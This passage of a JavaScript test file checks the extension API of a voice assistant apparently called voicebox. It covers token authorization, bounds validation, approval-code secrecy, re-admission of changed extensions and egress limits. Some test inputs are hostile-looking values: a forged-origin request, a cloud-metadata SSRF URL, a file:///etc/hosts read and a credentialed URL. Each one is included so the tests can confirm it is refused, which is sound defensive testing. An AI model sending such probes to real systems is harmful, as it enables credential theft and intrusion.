  assert.deepEqual(inv.extensions.find((e) => e.id === "web-search")?.bounds, { hosts: ["api.duckduckgo.com"], maxRequests: 20 });
});

test("API: DELETE /api/extensions/:id and POST/PATCH /api/extensions/reconfigure (voicebox-beads-ud5)", async () => {
  // 1. Reconfigure endpoint requires host token
  const unauthReconfig = await postJson("/api/extensions/reconfigure", { id: "web-search", bounds: { maxRequests: 50 }, confirm: true });
  assert.equal(unauthReconfig.ok, false);
  assert.equal(unauthReconfig.refused, "host-token-required");

  // 2. Reconfigure confirm-first disclosure
  const disclosure = await fetch(`${server.base}/api/extensions/reconfigure`, {
    method: "POST",
    headers: { "content-type": "application/json", "x-voicebox-host-token": hostToken() },
    body: JSON.stringify({ id: "web-search", bounds: { maxRequests: 50 } }),
  }).then((r) => r.json());
  assert.equal(disclosure.confirmFirst, true);
  assert.equal(disclosure.id, "web-search");
  assert.equal(disclosure.proposed.bounds.maxRequests, 50);

  // 2b. Reconfigure with invalid bounds refuses 400 bounds-invalid (voicebox-beads-ud5 must-fix)
  const negReqResp = await fetch(`${server.base}/api/extensions/reconfigure`, {
    method: "POST",
    headers: { "content-type": "application/json", "x-voicebox-host-token": hostToken() },
    body: JSON.stringify({ id: "web-search", bounds: { maxRequests: -10 }, confirm: true }),
  });
  assert.equal(negReqResp.status, 400);
  const negReq = await negReqResp.json();
  assert.equal(negReq.ok, false);
  assert.equal(negReq.refused, "bounds-invalid");

  const malformedReqResp = await fetch(`${server.base}/api/extensions/web-search`, {
    method: "PATCH",
    headers: { "content-type": "application/json", "x-voicebox-host-token": hostToken() },
    body: JSON.stringify({ bounds: { maxRequests: "invalid" } }),
  });
  assert.equal(malformedReqResp.status, 400);
  const malformedReq = await malformedReqResp.json();
  assert.equal(malformedReq.ok, false);
  assert.equal(malformedReq.refused, "bounds-invalid");

  const negBytesResp = await fetch(`${server.base}/api/extensions/web-search`, {
    method: "PATCH",
    headers: { "content-type": "application/json", "x-voicebox-host-token": hostToken() },
    body: JSON.stringify({ bounds: { maxBytes: -50 } }),
  });
  assert.equal(negBytesResp.status, 400);
  const negBytes = await negBytesResp.json();
  assert.equal(negBytes.ok, false);
  assert.equal(negBytes.refused, "bounds-invalid");

  // 3. Reconfigure confirmed updates bounds and reloads registry
  const reconfigured = await fetch(`${server.base}/api/extensions/reconfigure`, {
    method: "POST",
    headers: { "content-type": "application/json", "x-voicebox-host-token": hostToken() },
    body: JSON.stringify({ id: "web-search", bounds: { maxRequests: 50 }, confirm: true }),
  }).then((r) => r.json());
  assert.equal(reconfigured.ok, true);
  assert.equal(reconfigured.decision, "reconfigured");
  assert.equal(reconfigured.bounds.maxRequests, 50);

  let inv = await getJson("/api/extensions");
  assert.equal(inv.extensions.find((e) => e.id === "web-search")?.bounds?.maxRequests, 50);

  // 4. PATCH /api/extensions/:id also works with host token
  const patched = await fetch(`${server.base}/api/extensions/web-search`, {
    method: "PATCH",
    headers: { "content-type": "application/json", "x-voicebox-host-token": hostToken() },
    body: JSON.stringify({ bounds: { maxRequests: 100 } }),
  }).then((r) => r.json());
  assert.equal(patched.ok, true);
  assert.equal(patched.decision, "reconfigured");
  assert.equal(patched.bounds.maxRequests, 100);

  inv = await getJson("/api/extensions");
  assert.equal(inv.extensions.find((e) => e.id === "web-search")?.bounds?.maxRequests, 100);

  // 5. In-room session authorization (voicebox-beads-5jl)
  const roomHtml = await fetch(`${server.base}/`).then((r) => r.text());
  const tokenMatch = roomHtml.match(/<meta\s+name=["']voicebox-session-token["']\s+content=["']([a-f0-9]+)["']/i);
  assert.ok(tokenMatch, "served room HTML must carry the in-room session token");
  const sessionToken = tokenMatch[1];

  // In-room session token authorizes reconfigure without .token file
  const sessionReconfig = await fetch(`${server.base}/api/extensions/reconfigure`, {
    method: "POST",
    headers: { "content-type": "application/json", "x-voicebox-session-token": sessionToken },
    body: JSON.stringify({ id: "web-search", bounds: { maxRequests: 75 }, confirm: true }),
  }).then((r) => r.json());
  assert.equal(sessionReconfig.ok, true);
  assert.equal(sessionReconfig.decision, "reconfigured");
  assert.equal(sessionReconfig.bounds.maxRequests, 75);

  // Bogus session token from foreign caller is refused
  const foreignCall = await fetch(`${server.base}/api/extensions/reconfigure`, {
    method: "POST",
    headers: { "content-type": "application/json", "x-voicebox-session-token": "bogus-token-12345", Origin: "http://malicious.example.com" },
    body: JSON.stringify({ id: "web-search", bounds: { maxRequests: 99 }, confirm: true }),
  }).then((r) => r.json());
  assert.equal(foreignCall.ok, false);
  assert.equal(foreignCall.refused, "host-token-required");

  // 6. DELETE /api/extensions/:id requires authorization
  const unauthDelete = await fetch(`${server.base}/api/extensions/web-search`, { method: "DELETE" }).then((r) => r.json());
  assert.equal(unauthDelete.ok, false);
  assert.equal(unauthDelete.refused, "host-token-required");

  // 6. DELETE /api/extensions/:id revokes the running extension
  const deleted = await fetch(`${server.base}/api/extensions/web-search`, {
    method: "DELETE",
    headers: { "x-voicebox-host-token": hostToken() },
  }).then((r) => r.json());
  assert.equal(deleted.ok, true);
  assert.equal(deleted.decision, "revoked");

  inv = await getJson("/api/extensions");
  assert.equal(inv.extensions.find((e) => e.id === "web-search"), undefined);
});

test("HTTP: approval-request writes 0600 .pending-approval.json and code NEVER leaks into HTTP response body (voicebox-beads-62f)", async () => {
  await postJson("/api/extensions/proposals", {
    descriptor: {
      id: "httpclock",
      name: "HTTP Clock",
      runsIn: "host",
      capabilities: [],
      bounds: {},
      tools: [{ name: "httpclock", primitive: "now", description: "time" }],
    },
  });

  const resp = await fetch(`${server.base}/api/extensions/approval-request`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ id: "httpclock" }),
  });
  const responseBodyText = await resp.text();
  assert.equal(resp.status, 200);
  const data = JSON.parse(responseBodyText);
  assert.equal(data.ok, true);
  assert.equal(data.plan.id, "httpclock");

  // Read the code from the 0600 .pending-approval.json file on host disk
  const pendingFilePath = path.join(HOST_EXTENSIONS, ".pending-approval.json");
  assert.ok(existsSync(pendingFilePath), ".pending-approval.json must exist on host disk");
  const stat = statSync(pendingFilePath);
  assert.equal(stat.mode & 0o777, 0o600, ".pending-approval.json must have mode 0600");

  const pending = JSON.parse(readFileSync(pendingFilePath, "utf8"));
  assert.match(pending.code, /^\d{8}$/, "approval code must be an 8-digit string");

  // Security Invariant: The exact code string must NOT appear anywhere in the HTTP response body text
  assert(!responseBodyText.includes(pending.code), "approval code must NEVER leak into the HTTP response body");

  // Consuming the approval code via /api/extensions/approve deletes the pending file
  const approveResp = await fetch(`${server.base}/api/extensions/approve`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ id: "httpclock", requestId: data.requestId, code: pending.code }),
  });
  assert.equal(approveResp.status, 200);
  assert.equal(existsSync(pendingFilePath), false, ".pending-approval.json must be deleted upon consume");
});

// ── 15. n0n: a changed descriptor re-admitted through the real door updates the registry,
//        and the network request proves it — the new URL and the query reach the wire ──
test("n0n: re-admitting a changed descriptor updates the registry — the network request proves the new URL", async (t) => {
  // A local witness records what was actually requested. The assertion is on the request the
  // extension made, not on the server's own report.
  const seen = [];
  const witness = spinWitness((req, res) => {
    seen.push(req.url);
    res.writeHead(200, { "content-type": "application/json" });
    res.end(JSON.stringify({ marker: req.url.split("?")[0], query: new URL(req.url, "http://witness").searchParams.get("q") }));
  });
  await new Promise((r) => witness.listen(0, "127.0.0.1", r));
  const witnessPort = witness.address().port;
  t.after(() => new Promise((r) => witness.close(r)));

  const dir = mkdtempSync(path.join(os.tmpdir(), "voicebox-n0n-"));
  const ws = path.join(dir, "workspace");
  mkdirSync(ws, { recursive: true });
  const s = await startServer({ env: { VOICEBOX_WORKSPACE: ws, VOICEBOX_RESOLVER: "script" } });
  t.after(async () => { await s.stop(); rmSync(dir, { recursive: true, force: true }); });

  const hostHeaders = { "content-type": "application/json", "x-voicebox-host-token": s.hostToken };
  // The tool is named web_search because the resolver's extension verb for "web search for …"
  // is web_search — the same name the catalogue's web-search entry carries.
  const descriptor = (pathname) => ({
    id: "witness-search", name: "Witness Search", description: "n0n witness",
    source: "catalogue", runsIn: "host", capabilities: ["network"],
    bounds: { hosts: ["127.0.0.1"], maxRequests: 6 },
    tools: [{ name: "web_search", description: "x", primitive: "http-get", params: { url: `http://127.0.0.1:${witnessPort}${pathname}` } }],
  });
  const stage = (d) => fetch(`${s.base}/api/extensions/proposals`, {
    method: "POST", headers: hostHeaders, body: JSON.stringify({ descriptor: d }),
  }).then((r) => r.json());
  const admit = () => fetch(`${s.base}/api/extensions/admit`, {
    method: "POST", headers: hostHeaders, body: JSON.stringify({ id: "witness-search", confirm: true }),
  }).then((r) => r.json());
  const ask = (transcript) => fetch(`${s.base}/api/turn`, {
    method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ transcript }),
  }).then((r) => r.json());

  // 1. First admission: the original endpoint.
  assert.equal((await stage(descriptor("/original"))).state, "pending");
  const first = await admit();
  assert.equal(first.decision, "admitted", `first admission failed: ${JSON.stringify(first)}`);

  // 2. The n0n act: stage the SAME id with a CHANGED descriptor, then re-admit. Before the fix
  //    this refused 'duplicate-tool' — the loaded web_search counted as a collision with itself —
  //    and the registry kept the stale URL.
  assert.equal((await stage(descriptor("/updated"))).state, "pending");
  const second = await admit();
  assert.equal(second.decision, "admitted", `re-admission must pass the gate: ${JSON.stringify(second)}`);

  // 3. A turn through the resolver → callTool → the network. The witness is the proof: the NEW
  //    url served it, with the query on the wire.
  const turnResult = await ask("web search for n0n words");
  assert.equal(turnResult.result?.ok, true, `the re-admitted tool did not run: ${JSON.stringify(turnResult.result)}`);
  assert.equal(turnResult.result.servedBy, `http://127.0.0.1:${witnessPort}/updated?q=n0n+words`);
  assert.equal(JSON.parse(turnResult.result.body).query, "n0n words");
  assert.deepEqual(seen, ["/updated?q=n0n+words"], "the witness must have seen exactly the re-admitted URL");
  const ledger = readFileSync(path.join(s.extensionsDir, ".ledger.jsonl"), "utf8").trim().split("\n").map((l) => JSON.parse(l));
  assert.ok(ledger.some((e) => e.id === "witness-search" && e.decision === "reconfigured"), "the re-admission is recorded as a reconfiguration in the ledger");

  // 4. The other update door: reconfigure params, addressed by tool name (tools[i].params is
  //    what callHttp reads), changes the URL without a re-admission.
  const reconfig = await fetch(`${s.base}/api/extensions/reconfigure`, {
    method: "POST", headers: hostHeaders,
    body: JSON.stringify({ id: "witness-search", params: { web_search: { url: `http://127.0.0.1:${witnessPort}/reconfigured` } }, confirm: true }),
  }).then((r) => r.json());
  assert.equal(reconfig.decision, "reconfigured", `params reconfigure failed: ${JSON.stringify(reconfig)}`);
  const third = await ask("web search for third words");
  assert.equal(third.result?.ok, true, `the reconfigured tool did not run: ${JSON.stringify(third.result)}`);
  assert.equal(third.result.servedBy, `http://127.0.0.1:${witnessPort}/reconfigured?q=third+words`);

  // 5. A params key that names no tool is refused BY NAME, not silently ignored.
  const bogusResp = await fetch(`${s.base}/api/extensions/reconfigure`, {
    method: "POST", headers: hostHeaders,
    body: JSON.stringify({ id: "witness-search", params: { not_a_tool: { url: "http://127.0.0.1:1/" } }, confirm: true }),
  });
  assert.equal(bogusResp.status, 400);
  const bogus = await bogusResp.json();
  assert.equal(bogus.refused, "params-unknown-tool");
});

test("http-get refuses cloud metadata, non-http schemes, and credentialed URLs even when host-listed (#22)", async () => {
  await postJson("/api/extensions/proposals", {
    descriptor: {
      id: "egresscheck", name: "Egress Check", description: "checks http-get egress bounds",
      source: "model", runsIn: "host",
      capabilities: ["network"], bounds: { hosts: ["127.0.0.1", "169.254.169.254", "0.0.0.0"], maxRequests: 10 },
      tools: [{ name: "egresscheck", description: "GET url", primitive: "http-get", params: {} }],
    },
  });
  const r = await admitAsHost("egresscheck");
  assert.equal(r.decision, "admitted");

  const meta = await turn("run the tool egresscheck http://169.254.169.254/latest/meta-data/");
  assert.equal(meta.result?.ok, false);
  assert.equal(meta.result?.refused, "private-address-not-allowed");

  const unspec = await turn("run the tool egresscheck http://0.0.0.0:1/");
  assert.equal(unspec.result?.ok, false);
  assert.equal(unspec.result?.refused, "private-address-not-allowed");

  const badScheme = await turn("run the tool egresscheck file:///etc/hosts");
  assert.equal(badScheme.result?.ok, false);
  assert.equal(badScheme.result?.refused, "scheme-not-allowed");

  const creds = await turn(`run the tool egresscheck http://user:pass@127.0.0.1:${PROBE_PORT}/api/health`);
  assert.equal(creds.result?.ok, false);
  assert.equal(creds.result?.refused, "credentials-not-allowed");

  // Positive control: explicit declared loopback still succeeds.
  const ok = await turn(`run the tool egresscheck http://127.0.0.1:${PROBE_PORT}/api/health`);
  assert.equal(ok.result?.ok, true, `expected explicit 127.0.0.1 to succeed: ${JSON.stringify(ok.result)}`);
});
